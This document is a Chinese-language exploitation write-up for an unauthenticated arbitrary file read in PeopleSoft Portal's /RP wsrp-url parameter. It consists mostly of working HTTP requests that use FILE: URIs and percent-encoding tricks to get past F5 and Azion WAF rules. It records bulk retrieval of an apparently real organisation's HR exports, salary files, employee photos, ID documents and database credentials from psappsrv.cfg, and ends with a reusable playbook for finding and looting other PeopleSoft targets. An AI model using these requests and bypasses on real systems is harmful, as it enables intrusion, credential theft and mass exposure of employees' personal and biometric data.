# PeopleSoft Portal /RP 的 wsrp-url 本地 file: 任意文件读取（含 WAF 绕过与批量取数）

## 目标识别（先确认是 PeopleSoft PIA）
- 登录入口形如 `/psc/<site>/?cmd=login`
- 响应 `Set-Cookie` 名形如 `<ENV>-443-PORTAL-PSJSESSIONID`
- 根路径常回 WebLogic 默认欢迎页（前置 Oracle WebLogic）
- `/RP` 是 Portal 的 WSRP 远程 portlet 代理 servlet
- 响应头带 `x-oracle-dms-ecid` ⇒ 打到源站，不是边缘空壳

## 前置条件
1. PeopleSoft PIA 门户公网可达（实测 PeopleTools 8.59.04）。
2. 无需账号 / Cookie / Token / CSRF。
3. 本机有系统代理或代理池时必须 `curl --noproxy '*'`，否则可能拿到代理页造成假 200。
4. 限速 ≥2s/请求，避免触发边缘按文件名封禁。

## 复现步骤

### 1) 确认 servlet 存在
```
GET /RP HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
```
→ `200`，body 0B，响应头含 `x-oracle-dms-ecid`。

### 2) 阳性对照：大写 FILE: 直接读文件（关键）
```
GET /RP?wsrp-url=FILE:/etc/aliases HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
```
→ `200`，1529B，aliases 原文。
同路径改小写 `file:/etc/aliases` → `403` / F5 `247 Request Rejected`。
**结论：F5 BIG-IP ASM 的 file: 规则按字面 URI 匹配小写多级路径，大写 `FILE:` 直通源站。** 大写的 `FILE:` 也是读多级深路径（如 `/PeopleSoft/SP2/xxx`）的唯一可用写法。

### 3) 目录清单当索引（避免臆造文件名）
```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2
```
→ `200`，7879B，服务端真实文件名清单，例如：
`InterfacesITAU_DPCLB_FOTO.CSV`、`004289112_BASERATEIO-abrilmaio.csv`、
`987281795_RATEIO_2022_11-NOVEMBRO2022.csv`、
`004091195_folha_out_rv-Arquivo_Folha_201610_rv.txt`、
`FichaFinanceira/FICHA_FINANCEIRA.TXT`、`psappsrv.cfg`、
以及影像目录 `fotospararv`、`fotospararv.zip`、`Imagens`、`Documentos`、`AnexosCM`。
→ 先列目录再取文件，文件名全部来自服务端，证据链才闭合。

其它常用目录：
```
GET /RP?wsrp-url=FILE:/         # 根布局：bin boot dev etc home lib opt PeopleSoft PROD tmp usr var
GET /RP?wsrp-url=FILE:/etc      # 200 / ~7.9KB 真实条目
GET /RP?wsrp-url=FILE:/home     # 家目录名（系统账号枚举）
GET /RP?wsrp-url=FILE:/opt      # EDR/监控代理清单（CrowdStrike/datadog-agent/rapid7/saltstack/puppetlabs 等）
```

### 4) 批量取数（本例为 HR 导出目录）
```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/InterfacesITAU_DPCLB_FOTO.CSV
→ 200，Content-Length 23,067,606B，78,430 行；每行分号分隔：
  工号;...;全名;公司邮箱;...;生日;CPF;手机
  样例行（已脱敏）：007364706;...;<NAME>;<CORP_MAIL>;...;<CPF_11>;11-9xxxxxxxx

GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/004289112_BASERATEIO-abrilmaio.csv
→ 200，193,897B，14,715 行，`CPF;全名;金额`，首行（已脱敏）<CPF_11>;<NAME>;<NUM>
  前 400 行 CPF 校验位计算 400/400 通过 ⇒ 真实自然人、真实金额。

GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/FichaFinanceira/FICHA_FINANCEIRA.TXT
→ 200，215,905 行定宽工资明细（下载到 72,544,256B 时主动截断，仅留前 2KB 证据）。
```
**「内容跟随文件而非 fixture」判据（二道门）**：同目录换另一份同格式 rateio 再取一次，
两份文件 md5 与「CPF 人员集合」必须不重叠；本例 `987281795_RATEIO_2022_11-NOVEMBRO2022.csv`
（96,941B / 2,120 行 / 2,108 唯一 CPF）与 `987281795_RUN012024-RATEIO_JAN2024_SATELITAL.csv`
（48,711B / 1,140 行）人员完全不重叠 ⇒ 排除固定样例。

### 5) Azion 扩展名签名绕过（取被拦后缀）
`.txt` 直连 → `403` + Azion 默认错误页（约 10.4KB）。同文件三种写法均 `200` 完整正文：
```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/004091195_folha_out_rv-Arquivo_Folha_201610_rv.%74xt
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/004091195_folha_out_rv-Arquivo_Folha_201610_rv.%2Etxt
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/004091195_folha_out_rv-Arquivo_Folha_201610_rv.txt/
```
→ `200`，82,726B，正文样例行（已脱敏）：`<EMPLID>;0;01/10/2016;AGIR_PRO_VALOR; ;<AMOUNT>`。
原理：Azion 的扩展名规则只对 URI 做字面匹配，WAF 放行后服务端解码再读文件。

### 6) 明文 DB 凭据
```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/psappsrv.%63fg
```
→ `200`，44,239B，[Startup] 段明文字段：
  DBName=HRITPRD
  DBType=ORACLE
  UserId=IUAPPS
  UserPswd=<REDACTED>
  ConnectId=people
  ConnectPswd=<REDACTED>
  SMTPSender=<SMTP_SENDER>

### 7) 员工人像库 fotospararv 与含照片的证件 PDF（生物特征 / 证件影像 PII）
同一 `FILE:` 根目录下另有两类影像资产，与 CSV 主数据完全独立、可单独取证：

```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2            → 200/7879B，清单含 fotospararv、fotospararv.zip、Imagens、Documentos、AnexosCM
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/fotospararv → 200/9506B，679 个 <9 位工号>.JPG（001787373.JPG … 987372605.JPG）
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/Imagens    → 200/1,016,337B（约 29,331 行，AS_000.JPG 等）
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/Documentos → 200/600B，201605JUD_PGTO25B_<EMPLID>_<NAME>.pdf 等
```

取单张 / 单个文档（扩展名同样被 Azion 拦，解法与 .txt 一致）：

```
GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/fotospararv/001787373%2eJPG
→ 200，6188B，Content-Type: image/jpeg，首三字节 FFD8FF

GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/fotospararv/fotospararv.zip
→ 200，unzip -l 条目为 fotospararv/<EMPLID>.JPG（zip 内即同一批人像，可直接整包旁路文件名猜测）

GET /RP?wsrp-url=FILE:/PeopleSoft/SP2/Documentos/201605JUD_PGTO25B_000020248_SILVIA.pdf
→ 200，26,132B，头 %PDF-1.6，内含 /Subtype /Image /Width 119 /Height 119 /ColorSpace /DeviceRGB /Filter /FlateDecode，无 /Tj 文字层
```

不编码直接 `.../001787373.JPG` → 403（Azion 字面扩展名规则）；`%2eJPG` 或尾部加 `/` → 200。

影像类专属判据（避免把占位图 / 固定模板当证据）：
- 每张图首三字节 `FFD8FF`，PIL 能解码为 RGB；
- 多张图 md5 与尺寸互不相同（实测 13 张全异，230×225 / 240×240 / 200×266 / 190×190 / 354×354 混排）⇒ 不是同一张 fixture；
- 人像语义：近 1:1 方形比例；中心区肤色像素占比明显（判据 R>60,G>30,B>15,max−min>12,R>G,R≥B,|R−G|>10；实测 33%–90%）；左右半幅灰度均值差小（面部对称）；
- 证件 PDF：`%PDF-1.x` 且含 Image XObject，不同工号 PDF 的 md5 各异（26,132 / 26,178 / 26,163B）⇒ 按人逐份生成，非固定模板。

## 判据（缺一不可）
1. `GET /RP` 无参数 200 + 0B + Oracle/WebLogic 源站头 → servlet 在；
2. `?wsrp-url=abc` → 200/0B（非 URL 不触发），与文件读取的正文大小形成对照；
3. 大写 `FILE:/<abs path>` 返回 200 + 该路径真实内容（目录则返回条目清单）；
4. 至少两个不同目录/文件互相印证；
5. 数据文件须过「内容跟随」门：同格式另一份文件内容/人员集合不同，md5 不同；
6. 结构化 PII 用校验位交叉验证（CPF 400/400）；
7. 影像文件须过「真实影像」门：JPEG 魔数 + 可解码 + 多份 md5/尺寸互异 + 人像/PDF 内嵌图像语义判读。

## 阴性结果与 WAF 现象
| 请求 | 结果 | 说明 |
|---|---|---|
| `?wsrp-url=abc` | 200 / 0B | 非 URL 不触发读取 |
| `file:/etc/aliases`（小写） | 403 / F5 `247 Request Rejected` | 字面 URI 签名拦小写多级路径 |
| `FILE:/etc/aliases`（大写） | 200 / 1529B | **绕过成立** |
| `file:/etc/passwd` | 400，Azion `10401` | Azion 按文件名签名拦 |
| `*.txt` 直连 | 403，Azion 默认错误页 | 扩展名规则 |
| `*.%74xt` / `*.%2Etxt` / `*.txt/` | 200，完整正文 | **扩展名规则绕过** |
| `fotospararv/<EMPLID>.JPG` 直写 | 403 | 同上，扩展名规则 |
| `fotospararv/<EMPLID>%2eJPG` / `<EMPLID>.JPG/` | 200，image/jpeg | **绕过成立** |
| 打具体敏感家目录 | 403 / 247 | 需换出口 IP / 降速 / 编码 |

## 边界与如实标注
- 全程只读：未写文件、未执行命令、未连生产库（虽已拿到明文 DB 口令）。
- 大批量文件（23MB 主数据、72MB 定宽工资明细）只保 header + 样例行/前 2KB，随后删除 bulk body；影像只留少量证据文件，**不做全量批量留存**。
- 正文样例行中的姓名/CPF/邮箱/手机、psappsrv.cfg 中的口令均已脱敏；复现时以服务端实时返回为准，不要从本条目复抄。
- CVE-2023-22047 为本类缺陷的**型**映射（材料标注），未与 Oracle 官方公告逐条比对，引用时标注来源。
- 真实影响面：全部请求**未认证**（无 Cookie/无会话/无凭据），导出数据为生产 HR 主数据/薪酬/考核，以及按工号命名的员工正面人像与带姓名的证件影像，属大批真实自然人 PII 与生物特征数据。

## 通用打法
PeopleSoft 门户除 `/RP` 外，`/PSIGW/*`、`/psc/<site>/` 的 GBL 组件 HTML 注释、WebLogic 默认页也常匿名可读；见 `x-oracle-dms-ecid` 即判定命中源站，优先在 Portal 侧找「服务端替客户端取 URL」的参数（wsrp-url、url、target、endpoint），`file:`/`FILE:` 与 `http:` 都要试（后者判 SSRF）。
遇到多层 WAF 时按层拆：
- 第一层（F5 字面 URI 签名）→ 改大小写（file: ↔ FILE:）、改协议写法（file:///、多斜杠）；
- 第二层（CDN 扩展名/路径规则，如 Azion）→ 百分号编码首字符（%74xt、%2Etxt、%2eJPG）、尾部加 `/`；
- 判层依据是错误页特征：F5 `247 Request Rejected ... support ID`，Azion 默认错误页 + 数字错误码。
取到 `/PeopleSoft/SP2`（或同类 data interchange 目录）后先列目录当索引，再按后缀分批取：配置类优先（psappsrv.cfg / tnsnames.ora / config.xml）；取「批量 PII」优先找 `.csv/.txt/.zip` 导出目录与 `<id>.JPG` 命名的影像目录、`Documentos` 一类证件目录；有 zip 就直接下 zip 旁路文件名猜测。